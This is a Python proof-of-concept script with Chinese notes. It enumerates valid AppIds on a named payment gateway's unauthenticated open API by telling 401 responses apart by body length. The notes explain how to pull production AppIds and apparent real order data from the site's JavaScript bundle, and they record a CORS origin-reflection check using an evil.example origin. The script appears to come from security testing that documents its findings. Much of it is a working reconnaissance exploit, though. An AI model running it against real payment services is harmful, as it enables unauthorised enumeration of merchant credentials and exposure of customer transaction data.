#!/usr/bin/env python3
# pay.xpayb.com /open/v1/* —— 未认证 AppId 存在性预言
# 依赖: pip install requests
# 用法: python3 xpayb_open_api_appid_oracle.py [BASE] [appid ...]
#   BASE 默认 https://pay.xpayb.com；appid 可多个，也可从 stdin 读字典
#
# 判据:
#   HTTP 401 + body len == 37 + {"message":"无效 AppId"}        -> AppId 不存在
#   HTTP 401 + body len == 49 + {"message":"签名无效或已过期"}  -> AppId 存在（已进入验签分支）
#   其它长度/状态码 -> 不可判定（通常是四头缺失/格式错、代理污染、或接口变版）

import secrets
import sys
import time

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://pay.xpayb.com"
PATH = "/open/v1/oauth/session"
BODY = {"merchantNo": "M10001", "returnUrl": "https://example.com/cb", "state": "s1"}


def probe(appid, sess):
    ts = str(int(time.time()))
    nonce = secrets.token_hex(16)      # 32 hex
    sign = "0" * 64                    # 任意可解析的 64 hex，仅用于通过前置格式校验
    headers = {
        "Content-Type": "application/json",
        "X-XPAY-App-Id": appid,
        "X-XPAY-Timestamp": ts,
        "X-XPAY-Nonce": nonce,
        "X-XPAY-Sign": sign,
    }
    # trust_env=False: 不吃系统 http(s)_proxy / .netrc，避免记录代理改写响应造成假阳性
    sess.trust_env = False
    r = sess.post(BASE + PATH, headers=headers, json=BODY, timeout=20, verify=False)
    return r.status_code, len(r.content), r.text


def verdict(status, n, text):
    if status == 401 and n == 37 and "无效 AppId" in text:
        return "NOT-EXISTS"
    if status == 401 and n == 49 and "签名" in text:
        return "EXISTS"
    return "UNKNOWN"


def main():
    targets = sys.argv[2:]
    if not targets:
        targets = [l.strip() for l in sys.stdin if l.strip()]

    sess = requests.Session()
    for appid in targets:
        try:
            status, n, text = probe(appid, sess)
        except Exception as e:                      # noqa: BLE001
            print(f"{appid:28} ERROR {e}")
            continue
        print(f"{appid:28} {status} len={n:<3} {verdict(status, n, text):9} :: {text[:80]}")
        time.sleep(1.0)                             # 串行，别把它当爆破口


if __name__ == "__main__":
    main()


# ---------------------------------------------------------------------------
# 取证要点 / 判据说明
# ---------------------------------------------------------------------------
# 【为什么看长度而不是看文案】
#   「无效 AppId」(37B) 与「签名无效或已过期」(49B) 之外，网关还可能回其它 message；
#   长度是本次实测最稳的二分依据。若后续版本文案换字但长度仍为 37/49，照旧可用。
#
# 【两发基线，务必先做】
#   app_m99999（明显不存在的） -> 37B
#   任一已知有效 AppId          -> 49B
#   两发不成立（都为 37 或都为 49）时不要继续批量，先排查四头/代理/版本。
#
# 【AppId 的来源（零成本）】
#   GET https://www.xpayb.com/ -> HTML 里的 /assets/index-<hash>.js
#   GET 该 JS -> grep '"appId":"' 与 "orderNo"/"amount"/"paidAt"
#   官网文档/回调示例里的样例报文常直接使用生产 AppId（本次实测如此）。
#   同时会带出订单号/金额/支付时间等疑似真实交易样例 —— 属于客户数据，取证时脱敏，不要扩散。
#
# 【阴性对照】
#   文档演示 AppId（形如 app_demo_*）在生产返回 37B；
#   文档示例 secret 离线复算出的签名是演示生成，拿去重放只会得到「签名无效或已过期」，
#   不构成认证绕过，别把它当第二条漏洞。
#
# 【同域 CORS（配置缺陷，勿夸大）】
#   OPTIONS /open/v1/oauth/session
#     Origin: https://evil.example
#     Access-Control-Request-Method: POST
#     Access-Control-Request-Headers: x-xpay-app-id,x-xpay-timestamp,x-xpay-nonce,x-xpay-sign,content-type
#   -> 200 + Access-Control-Allow-Origin: <逐字反射> + Allow-Credentials: true
#   开放 API 走 AppId + HMAC 而非 Cookie 会话，当前不能跨源利用；仅记为配置收紧项。
#
# 【已证否（不要重复投入）】
#   - HMAC 签名 / 时间窗 / accessToken / IP 白名单：实测严格，换 Sign、重放时间戳均 401。
#   - 不带齐四头直接读 401 文案判 AppId：落在前置头校验分支，假阴性。